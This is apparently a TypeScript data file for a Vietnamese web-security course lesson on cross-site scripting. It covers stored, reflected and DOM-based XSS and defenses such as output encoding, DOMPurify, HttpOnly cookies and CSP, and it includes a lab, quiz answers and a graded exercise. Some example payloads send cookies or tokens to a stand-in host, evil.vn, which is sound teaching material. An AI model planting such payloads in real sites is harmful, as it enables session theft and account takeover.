import type { Lesson } from '../../types';

export const m10_01_xss: Lesson = {
  slug: 'm10-01-xss',
  module: 10,
  order: 1,
  code: '10.1',
  simulator: 'xss-demo',
  title: 'XSS (Cross-Site Scripting)',
  subtitle: 'Hiểu sâu 3 dạng XSS (Stored, Reflected, DOM-based), cách kẻ tấn công chèn `<script>` đánh cắp phiên đăng nhập qua ô bình luận và phòng thủ đa tầng với Output Encoding, HttpOnly & CSP.',
  minutes: 18,
  level: 'intermediate',
  outcomes: [
    'Phân biệt chính xác cơ chế của 3 dạng XSS: Stored XSS, Reflected XSS và DOM-based XSS',
    'Giải thích vì sao XSS nguy hiểm hơn nhiều so với việc chỉ đọc trộm `document.cookie`',
    'Áp dụng phòng thủ đúng gốc: Context-aware Output Encoding, tránh `innerHTML` / `dangerouslySetInnerHTML`, dùng DOMPurify khi cần HTML',
    'Thiết lập lớp phòng thủ chiều sâu (Defense in Depth) bằng `HttpOnly` Cookie và `Content-Security-Policy` (CSP)',
  ],
  nodes: [
    { id: 'attacker', kind: 'attacker', label: 'Kẻ tấn công', sublabel: 'Chèn <script> độc hại', x: 140, y: 120 },
    { id: 'victim', kind: 'browser', label: 'Trình duyệt nạn nhân', sublabel: 'Đang đăng nhập shop.vn', x: 140, y: 340 },
    { id: 'server', kind: 'server', label: 'Web Server', sublabel: 'Render HTML không escape', x: 500, y: 230 },
    { id: 'db', kind: 'db', label: 'Database', sublabel: 'Lưu bình luận chứa JS', x: 840, y: 120 },
    { id: 'evil', kind: 'attacker', label: 'Server của Hacker', sublabel: 'Nhận trộm Cookie/Token', x: 840, y: 340 },
  ],
  edges: [
    { from: 'attacker', to: 'server', label: 'POST bình luận độc' },
    { from: 'server', to: 'db', label: 'Lưu & đọc bình luận' },
    { from: 'victim', to: 'server', label: 'GET trang sản phẩm' },
    { from: 'victim', to: 'evil', label: 'Rò rỉ dữ liệu ngầm!', dashed: true },
  ],
  steps: [
    {
      title: 'Bước 1 (Stored XSS): Hacker gửi bình luận có giấu thẻ `<script>` vào DB',
      shortTitle: 'Chèn <script>',
      phase: 'problem',
      body: 'Thay vì viết "Hàng đẹp quá!", kẻ tấn công gửi bình luận: `Hàng đẹp! <script>fetch("https://evil.vn/?c="+document.cookie)</script>`. Server không kiểm soát mà lưu nguyên xi chuỗi đó vào Database!',
      visibleNodes: ['attacker', 'server', 'db'],
      highlight: ['attacker', 'db'],
      packets: [
        { from: 'attacker', to: 'server', type: 'error', label: 'POST /comments (<script>...)' },
        { from: 'server', to: 'db', type: 'error', label: 'INSERT nguyên chuỗi HTML độc!' },
      ],
      metrics: { 'Loại tấn công': 'Stored XSS', 'Phạm vi ảnh hưởng': 'MỌI người xem trang!' },
    },
    {
      title: 'Bước 2: Nạn nhân mở trang → Trình duyệt hiểu nhầm bình luận là CODE thật!',
      shortTitle: 'Thực thi JS',
      phase: 'problem',
      body: 'Bạn An mở trang sản phẩm. Server nhúng thẳng bình luận từ DB vào trang HTML. Trình duyệt KHÔNG thể phân biệt đâu là `<script>` của lập trình viên, đâu là `<script>` của hacker — nó **chạy toàn bộ mã độc với đầy đủ quyền của bạn An**!',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['victim', 'server'],
      packets: [
        { from: 'victim', to: 'server', type: 'request', label: 'GET /product/99' },
        { from: 'db', to: 'server', type: 'response', label: 'Trả bình luận chứa <script>' },
        { from: 'server', to: 'victim', type: 'error', label: 'HTML trộn lẫn mã độc!' },
      ],
      metrics: { 'Quyền của mã độc': 'Ngang bằng chính nạn nhân!', 'Dấu hiệu mắt thường': 'Hoàn toàn vô hình' },
    },
    {
      title: 'Bước 3: Mã độc âm thầm gửi trộm Session Cookie / Token về máy Hacker',
      shortTitle: 'Đánh cắp phiên',
      phase: 'problem',
      body: 'Đoạn JavaScript chạy ngầm trong trình duyệt bạn An, đọc trộm `document.cookie` hoặc `localStorage.getItem("jwt")` rồi bí mật bắn sang `evil.vn` — hoặc tệ hơn, gọi thẳng `fetch("/api/change-email")` chiếm đoạt tài khoản!',
      visibleNodes: ['victim', 'evil'],
      highlight: ['victim', 'evil'],
      packets: [
        { from: 'victim', to: 'evil', type: 'error', label: 'GET https://evil.vn/?c=sid=9f82a1' },
      ],
      metrics: { 'Hậu quả': 'Chiếm tài khoản (Account Takeover)' },
    },
    {
      title: 'Lớp phòng thủ 1 (Gốc rễ): Output Encoding — Biến `<` thành `&lt;`!',
      shortTitle: 'Output Escape',
      phase: 'solution',
      body: 'Cách chặn XSS triệt để nhất là **Output Encoding (Escape)** trước khi hiển thị: biến `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`. Khi đó trình duyệt chỉ in ra dòng chữ vô hại `<script>...` như văn bản thuần chứ tuyệt đối KHÔNG thực thi!',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['server', 'victim'],
      packets: [
        { from: 'server', to: 'victim', type: 'response', label: '&lt;script&gt;... (Chỉ là chữ thường!)' },
      ],
      metrics: { 'Thực thi JS độc': '0% (Bị vô hiệu hóa)', 'Mặc định trên': 'React / Vue / Angular' },
    },
    {
      title: 'Lớp phòng thủ 2 & 3 (Chiều sâu): `HttpOnly` Cookie + `Content-Security-Policy`',
      shortTitle: 'HttpOnly & CSP',
      phase: 'solution',
      body: 'Phòng khi lập trình viên lỡ sơ sẩy 1 chỗ `innerHTML`: (1) Đặt **`HttpOnly`** cho session cookie để JS không đọc được `document.cookie`, và (2) Bật header **`Content-Security-Policy` (CSP)** chặn mọi inline script và chỉ cho phép tải JS từ nguồn tin cậy có `nonce`!',
      visibleNodes: ['victim', 'server', 'evil'],
      highlight: ['victim'],
      packets: [
        { from: 'server', to: 'victim', type: 'response', label: 'CSP: script-src \'self\' \'nonce-a8f\'' },
        { from: 'victim', to: 'evil', type: 'lost', label: 'Trình duyệt CHẶN chạy inline script!' },
      ],
      metrics: { 'Chống đọc Cookie': 'HttpOnly', 'Chống chạy script lạ': 'CSP Nonce' },
    },
    {
      title: 'Tóm tắt: Nguyên tắc vàng "Dữ liệu không bao giờ được chạy như Code"',
      shortTitle: 'Tóm tắt',
      phase: 'recap',
      body: 'Luôn xem mọi dữ liệu từ user (URL, bình luận, tên hiển thị) là **không tin cậy**: dùng `textContent` thay vì `innerHTML`, escape đúng ngữ cảnh, lọc bằng `DOMPurify` nếu bắt buộc render Rich Text, và khóa thêm bằng `HttpOnly` + `CSP`.',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['server', 'victim'],
      packets: [
        { from: 'server', to: 'victim', type: 'response', label: 'Escape + HttpOnly + CSP' },
      ],
      metrics: { 'Xếp hạng OWASP': 'Luôn trong Top rủi ro Web' },
    },
  ],
  theory: {
    intro:
      'XSS (Cross-Site Scripting) xảy ra khi ứng dụng trộn lẫn dữ liệu do người dùng nhập vào cùng mã HTML/JavaScript mà không tách bạch ranh giới, khiến trình duyệt thực thi dữ liệu đó như một đoạn chương trình hợp lệ của chính website.',
    beginnerAnalogy: {
      headline: 'XSS giống như việc MC truyền hình đọc nhầm "lệnh điều khiển trường quay" bị khán giả lén ghi vào tờ giấy lời chúc!',
      story:
        '- Chương trình ca nhạc cho khán giả gửi tờ giấy chúc mừng lên để MC đọc trên sóng trực tiếp.\n- Một kẻ phá rối viết vào tờ giấy: *"Chúc mừng sinh nhật Lan! [LỆNH ĐẠO DIỄN: Hãy rút hết tiền quỹ từ thiện chuyển sang tài khoản số 999!]"*.\n- Vì không có ai kiểm duyệt ranh giới giữa **lời chúc (Data)** và **lệnh trường quay (Code)**, cả trường quay lập tức làm theo mệnh lệnh giả mạo đó!\n- **Output Encoding** giống như việc bỏ mọi lời chúc của khán giả vào trong dấu ngoặc kép *"Khán giả viết nguyên văn rằng: ..."* để nhân viên trường quay biết chắc đó chỉ là lời đọc, tuyệt đối không phải lệnh thực thi!',
      mapping: [
        { realLife: 'Tờ giấy lời chúc khán giả gửi lên', techConcept: 'Untrusted User Input', meaning: 'Bình luận, tham số URL `?q=`, tên tài khoản, nội dung bài viết.' },
        { realLife: 'Trường quay làm theo lệnh lén ghi trong giấy', techConcept: 'XSS Execution', meaning: 'Trình duyệt thực thi mã JavaScript độc hại dưới danh nghĩa origin của website.' },
        { realLife: 'Đóng khung rõ ràng đâu là văn bản đọc, không phải lệnh', techConcept: 'Output Encoding / `textContent`', meaning: 'Biến ký tự đặc biệt HTML (`<`, `>`, `"`, `\'`) thành HTML entities vô hại.' },
        { realLife: 'Nội quy chỉ nghe lệnh có dấu mộc đỏ của đạo diễn', techConcept: 'CSP (`script-src \'nonce-...\'`)', meaning: 'Trình duyệt chỉ cho phép chạy những thẻ `<script>` mang đúng mã nonce bí mật do server cấp.' },
      ],
    },
    sections: [
      {
        heading: 'Phân biệt 3 dạng XSS phổ biến nhất',
        paragraphs: [
          'Hiểu rõ nơi mã độc được lưu trữ và nơi nó được thực thi giúp bạn biết cần rà soát Backend hay Frontend:',
        ],
        table: {
          headers: ['Loại XSS', 'Mã độc đi đường nào?', 'Ví dụ thực tế điển hình'],
          rows: [
            ['**Stored XSS** (Nguy hiểm nhất)', 'Lưu vào Database rồi phát lại cho mọi người dùng xem trang.', 'Bình luận sản phẩm, tiểu sử (bio), tên hiển thị, nội dung ticket hỗ trợ gửi cho Admin xem.'],
            ['**Reflected XSS**', 'Nằm trong URL/request và bị server in ngược ngay ra HTML trang kết quả.', 'Link lừa đảo `shop.vn/search?q=<img src=x onerror=alert(1)>` gửi qua chat cho nạn nhân bấm.'],
            ['**DOM-based XSS**', 'Không hề đi qua server — mã JS ở Frontend tự đọc `location.hash` / `location.search` rồi gán thẳng vào `innerHTML`.', 'Code JS viết `el.innerHTML = "Xin chào " + new URLSearchParams(location.search).get("name")`!'],
          ],
        },
      },
      {
        heading: 'Code dễ dính XSS vs Code an toàn trong Frontend hiện đại',
        paragraphs: [
          'Ngay cả khi dùng React/Vue (vốn tự escape `{text}`), lập trình viên vẫn thường tự mở lỗ hổng XSS qua `dangerouslySetInnerHTML`, `v-html` hoặc chèn `javascript:` vào thuộc tính `href`!',
        ],
        code: {
          language: 'tsx',
          caption: 'Những cái bẫy XSS kinh điển ngay cả trong React / JavaScript hiện đại',
          content: `// ❌ LỖ HỔNG 1: Gán thẳng dữ liệu user vào innerHTML
commentBox.innerHTML = userComment;
// ✅ AN TOÀN: Dùng textContent (trình duyệt không bao giờ parse HTML)
commentBox.textContent = userComment;

// ❌ LỖ HỔNG 2: Link href không kiểm tra giao thức → user nhập "javascript:alert(1)"!
<a href={userWebsite}>Xem hồ sơ</a>
// ✅ AN TOÀN: Chỉ cho phép https:// hoặc http://
const safeUrl = /^https?:\\/\\//i.test(userWebsite) ? userWebsite : '#';
<a href={safeUrl} rel="noopener noreferrer">Xem hồ sơ</a>

// ✅ AN TOÀN KHI BẮT BUỘC HIỂN THỊ RICH HTML (bài viết blog):
// Lọc sạch mọi thẻ <script>, onerror, onload bằng DOMPurify!
import DOMPurify from 'dompurify';
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(articleHtml) }} />`,
        },
      },
    ],
    edgeCases: [
      {
        title: 'XSS qua thuộc tính `href="javascript:..."` mà không cần 1 dấu `<` hay `>` nào!',
        scenario: 'Lập trình viên chỉ lọc xóa ký tự `<` và `>`, sau đó đưa URL trang cá nhân của user vào `<a href="{url}">`.',
        impact: 'Kẻ tấn công điền `javascript:fetch("https://evil.vn?t="+localStorage.token)` → khi nạn nhân bấm vào link, mã độc chạy ngay lập tức!',
        mitigation: 'Escape HTML là chưa đủ cho ngữ cảnh URL! Luôn kiểm tra **Allow-list giao thức** (`http://`, `https://`, `mailto:`) bằng `new URL(input).protocol`.',
      },
      {
        title: 'Lưu JWT trong `localStorage` gặp XSS → mất toàn bộ phiên dài hạn!',
        scenario: 'Ứng dụng SPA lưu Access Token và Refresh Token trong `localStorage` để tiện gọi API.',
        impact: 'Chỉ cần 1 thư viện npm bên thứ 3 hoặc 1 lỗ hổng XSS nhỏ xuất hiện, 1 dòng `localStorage.getItem("refresh_token")` lấy sạch chìa khóa của mọi người dùng!',
        mitigation: 'Ưu tiên lưu phiên đăng nhập trong **`HttpOnly; Secure; SameSite=Lax` Cookie** thay vì `localStorage`, kết hợp CSP chặt.',
      },
    ],
    juniorVsSenior: [
      {
        topic: 'Cách chống XSS cho ô nhập liệu',
        junior: 'Viết regex tự chế ở Backend `input.replace("<script>", "")` rồi yên tâm đi ngủ (kẻ tấn công gõ `<ScRiPt>` hoặc `<img src=x onerror=...>` là qua mặt ngay!).',
        senior: 'Không bao giờ dùng blacklist regex tự chế! Phòng thủ tại **điểm xuất dữ liệu (Output Encoding)** đúng ngữ cảnh, dùng **DOMPurify** nếu cần Rich HTML, và khóa thêm tầng **CSP**.',
      },
    ],
    myths: [
      {
        myth: 'Dùng React / Vue / Angular rồi thì 100% miễn nhiễm với XSS.',
        truth: 'Các framework hiện đại tự động escape nội dung text (`{value}`), giúp chặn phần lớn XSS cơ bản. Nhưng bạn VẪN bị dính XSS ngay lập tức nếu dùng `dangerouslySetInnerHTML`, `v-html`, gán URL `javascript:` vào `href`, hoặc dùng thư viện vẽ biểu đồ/markdown cũ có lỗ hổng.',
      },
    ],
    references: [
      { label: 'OWASP — Cross Site Scripting Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' },
      { label: 'MDN — Content Security Policy (CSP)', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP' },
    ],
  },
  realWorld: [
    {
      app: 'Samy Worm (MySpace) & các sự cố XSS trên diễn đàn lớn',
      tag: 'Stored XSS lan truyền',
      title: '1 lỗ hổng Stored XSS lây nhiễm cho 1 triệu tài khoản chỉ trong 20 giờ!',
      story:
        'Trong vụ tấn công Samy Worm kinh điển, một đoạn mã XSS nhỏ cài trong trang hồ sơ cá nhân tự động làm 2 việc với bất kỳ ai ghé xem: (1) tự kết bạn với tác giả, và (2) **tự sao chép chính đoạn mã độc đó vào hồ sơ của nạn nhân**. Chỉ sau 20 giờ, hơn 1 triệu tài khoản bị lây nhiễm, buộc toàn bộ mạng xã hội phải tắt server khẩn cấp. Bài học này trực tiếp thúc đẩy sự ra đời của các bộ sanitizer chuẩn như DOMPurify và header CSP ngày nay.',
      takeaway: 'Một lỗ hổng Stored XSS ở nơi nhiều người xem (hoặc Admin xem) có sức công phá theo cấp số nhân.',
    },
  ],
  lab: {
    folderPath: 'labs/m10-01-xss-escape',
    summary: 'Thực hành phân biệt `innerHTML` (dính XSS) vs `textContent` (an toàn) và kiểm tra cách HTML Escaping vô hiệu hóa payload `<img onerror=...>` ngay trong Console/Node.js.',
    tools: ['Trình duyệt (DevTools Console)', 'Node.js'],
    steps: [
      {
        title: 'Kiểm chứng sự khác biệt giữa `innerHTML` và `textContent`',
        instruction: 'Mở bất kỳ trang trống nào (`about:blank`) → mở F12 Console và chạy thử đoạn mã bên dưới để thấy payload `<img onerror>` chỉ kích hoạt khi dùng `innerHTML`.',
        command: 'const p = `<img src=x onerror="console.warn(\'XSS DA CHAY!\')">`; const safe = document.createElement("div"); safe.textContent = p; document.body.append(safe); console.log("An toan voi textContent:", safe.innerHTML);',
        expectedOutput: 'Trình duyệt tự chuyển thành `&lt;img src=x onerror=...&gt;` và KHÔNG hề kích hoạt `console.warn`!',
      },
      {
        title: 'Viết hàm kiểm tra URL an toàn chặn `javascript:` URI',
        instruction: 'Chạy đoạn script Node.js sau để kiểm thử các URL độc hại hay bị bỏ sót.',
        command: 'node -e "const isSafe=u=>{try{return [\'http:\',\'https:\'].includes(new URL(u).protocol);}catch{return false;}};[\'https://shop.vn\',\'javascript:alert(1)\',\'  JaVaScRiPt:alert(1)\'].forEach(u=>console.log(u,\'=>\',isSafe(u)));"',
        expectedOutput: 'https://shop.vn => true | hai chuỗi javascript: đều => false.',
      },
    ],
    reflectionQuestions: [
      'Tại sao `HttpOnly` Cookie KHÔNG ngăn được hoàn toàn hậu quả của XSS, mà chỉ là lớp giảm nhẹ thiệt hại?',
      'Nếu ứng dụng có khung soạn thảo bài viết (Bold, Italic, Link) cần lưu HTML, bạn sẽ làm gì để vừa hiển thị đẹp vừa chống được XSS?',
    ],
  },
  quiz: [
    {
      id: 'm10-01-q1',
      kind: 'single',
      prompt: 'Điểm khác biệt cốt lõi giữa **Stored XSS** và **Reflected XSS** là gì?',
      options: [
        'Stored XSS được lưu bền vững trong Database/Server và tự kích hoạt với mọi người xem trang; Reflected XSS nằm trong URL/request và chỉ kích hoạt khi nạn nhân bấm vào link độc hại đó',
        'Stored XSS chỉ xảy ra trên Safari, Reflected XSS chỉ xảy ra trên Chrome',
        'Reflected XSS nguy hiểm hơn vì tự xóa Database',
        'Stored XSS không cần JavaScript',
      ],
      correctIndex: 0,
      explanation: 'Stored XSS (Persistent) lưu ngay trong hệ thống (như bình luận) nên tự động tấn công hàng loạt nạn nhân không cần lừa họ bấm link lạ.',
    },
    {
      id: 'm10-01-q2',
      kind: 'single',
      prompt: 'Phương pháp phòng thủ ĐÚNG GỐC để hiển thị một chuỗi văn bản bình thường của người dùng lên DOM mà không bị XSS là gì?',
      options: [
        'Dùng `element.innerHTML = userInput.replace("<script>", "")`',
        'Dùng `element.textContent = userInput` (hoặc Output Encoding biến `<`, `>`, `"`, `\'` thành HTML entities)',
        'Chặn người dùng không được gõ chữ `alert`',
        'Mã hóa Base64 rồi gán vào `innerHTML`',
      ],
      correctIndex: 1,
      explanation: '`textContent` (và mặc định của React/Vue `{text}`) không bao giờ phân tích cú pháp HTML nên miễn nhiễm hoàn toàn với HTML/JS injection.',
    },
    {
      id: 'm10-01-q3',
      kind: 'incident',
      context: 'Một trang web React không hề dùng `dangerouslySetInnerHTML`, nhưng cho phép người dùng dán link Facebook/Website vào ô "Trang cá nhân" rồi hiển thị `<a href={user.website}>Trang cá nhân</a>`. Nhân viên kiểm duyệt bấm vào hồ sơ của 1 tài khoản lạ thì bị đánh cắp phiên đăng nhập!',
      prompt: 'Lỗ hổng XSS xảy ra bằng cách nào và sửa ra sao?',
      options: [
        'Do React bị lỗi escape thẻ `<a>`',
        'Kẻ tấn công nhập chuỗi bắt đầu bằng `javascript:...` vào ô Website → cần kiểm tra allow-list giao thức chỉ cho phép `http://` và `https://`',
        'Do thiếu thuộc tính `target="_blank"`',
        'Do trang web chưa bật Gzip',
      ],
      correctIndex: 1,
      explanation: 'HTML escaping không chặn được URI scheme `javascript:...` bên trong thuộc tính `href`. Bắt buộc kiểm tra `protocol` chỉ thuộc `http:` hoặc `https:`.',
    },
    {
      id: 'm10-01-q4',
      kind: 'single',
      prompt: 'Khi một website ĐÃ có lỗi XSS, cờ `HttpOnly` trên Session Cookie giúp bảo vệ điều gì?',
      options: [
        'Chặn hoàn toàn mọi mã JavaScript độc hại không thể chạy được',
        'Ngăn mã JavaScript độc hại đọc trực tiếp giá trị Cookie qua `document.cookie` để mang về máy hacker (dù JS vẫn có thể gọi API thay mặt user ngay trong tab đó)',
        'Tự động sửa lại câu truy vấn SQL',
        'Biến XSS thành CSRF',
      ],
      correctIndex: 1,
      explanation: '`HttpOnly` khóa quyền đọc `document.cookie`, giảm nhẹ mức độ rò rỉ phiên vĩnh viễn nhưng vẫn cần vá tận gốc XSS.',
    },
    {
      id: 'm10-01-q5',
      kind: 'single',
      prompt: 'Header `Content-Security-Policy` (CSP) hỗ trợ chặn XSS ở lớp trình duyệt bằng cơ chế nào?',
      options: [
        'Ẩn địa chỉ IP của server',
        'Cấm chạy inline script (`<script>...</script>`, `onerror=...`) và chỉ cho phép thực thi script đến từ nguồn tin cậy hoặc khớp mã `nonce` ngẫu nhiên do server cấp',
        'Tự động chuyển mọi thẻ `<div>` thành `<span>`',
        'Tăng tốc độ nén Brotli',
      ],
      correctIndex: 1,
      explanation: 'CSP là hàng rào phòng thủ chiều sâu cực mạnh: kể cả kẻ xấu có chèn được `<script>` vào HTML, trình duyệt vẫn từ chối thực thi nếu không khớp chính sách CSP/nonce.',
    },
  ],
  interview: [
    {
      question: 'Nếu một hệ thống cần lưu tên người dùng như `O\'Brien & <Co>` vào Database, bạn nên HTML-escape nó LÚC LƯU vào DB (Input) hay LÚC HIỂN THỊ ra HTML (Output)?',
      answer:
        'Luôn lưu dữ liệu gốc (sau khi validate độ dài/định dạng) và thực hiện **Context-aware Output Encoding ngay lúc hiển thị**! Vì cùng một dữ liệu `O\'Brien & <Co>` có thể được xuất ra nhiều nơi khác nhau: trên HTML cần `&lt;`, trong JSON API cần giữ nguyên chữ gốc, trên App Mobile iOS/Android hoặc file Excel nếu bị escape sẵn thành `&amp;` sẽ hiển thị sai xấu xí!',
    },
  ],
  deliverable: {
    title: 'Kiểm toán & vá 3 lỗ hổng XSS trong 1 trang diễn đàn nhỏ',
    brief: `Một trang diễn đàn đang có 3 đoạn code sau:
1) Trang tìm kiếm: \`res.send("<h1>Kết quả cho: " + req.query.q + "</h1>")\`
2) Ô bài viết Rich Text (cho phép in đậm, chèn ảnh): \`<div dangerouslySetInnerHTML={{ __html: post.body }} />\`
3) Nút liên kết ngoài: \`<a href={user.blogUrl}>Blog của tôi</a>\`
Hãy chỉ rõ loại XSS từng chỗ, viết payload khai thác thử (vô hại kiểu \`alert(1)\`) và viết lại code vá chuẩn + đề xuất 1 dòng header CSP bảo vệ bổ sung.`,
    rubric: [
      '35% Xác định đúng: (1) Reflected XSS, (2) Stored XSS, (3) Stored/DOM XSS qua `javascript:` URI',
      '35% Vá chuẩn từng chỗ: HTML escape/template engine cho (1), DOMPurify cho (2), allow-list `http:/https:` cho (3)',
      '30% Viết được header CSP hợp lý không chứa `unsafe-inline` cho `script-src`',
    ],
    sampleSolution: `- **1) Reflected XSS:** Payload \`?q=<img src=x onerror=alert(1)>\`. *Vá:* Dùng template engine tự escape (EJS \`<%= q %>\`) hoặc escape HTML entities trước khi đưa vào chuỗi.\n- **2) Stored XSS:** Payload chèn \`<script>...</script>\` trong \`post.body\`. *Vá:* Lọc sạch bằng \`DOMPurify.sanitize(post.body)\` (tốt nhất sanitize cả ở server khi lưu lẫn trước khi render).\n- **3) \`javascript:\` XSS:** Payload \`blogUrl = "javascript:alert(1)"\`. *Vá:* Kiểm tra \`new URL(url).protocol\` chỉ chấp nhận \`http:\` hoặc \`https:\`.\n- **4) Lớp CSP bổ sung:** \`Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-<random>'; object-src 'none'; base-uri 'self'\`.`,
  },
  viva: [
    {
      role: 'Security Lead',
      question: 'Tại sao nếu cấu hình `Content-Security-Policy: script-src \'self\' \'unsafe-inline\'` thì gần như mất sạch tác dụng chống XSS?',
      expectedPoints: 'Bởi vì từ khóa `\'unsafe-inline\'` cho phép trình duyệt thực thi TẤT CẢ các thẻ `<script>...</script>` viết trực tiếp trong HTML và các thuộc tính sự kiện `onerror=...` — đúng là cánh cửa chính mà kẻ tấn công XSS lợi dụng! Thay vào đó phải dùng `\'nonce-<random>\'` hoặc `\'strict-dynamic\'`.',
    },
    {
      role: 'Tech Lead',
      question: 'Đội sản phẩm bảo: "Mình chỉ cho phép nhập ở trang Admin nội bộ thôi, cần gì chống XSS?". Bạn trả lời sao?',
      expectedPoints: 'Cực kỳ nguy hiểm vì **Blind XSS**! Dữ liệu từ khách hàng ngoài (như tên khách, địa chỉ giao hàng, tiêu đề ticket CSKH) thường được hiển thị trong trang Admin nội bộ — nếu trang Admin không escape, mã độc sẽ chạy ngay với quyền Super Admin cao nhất của hệ thống!',
    },
  ],
};
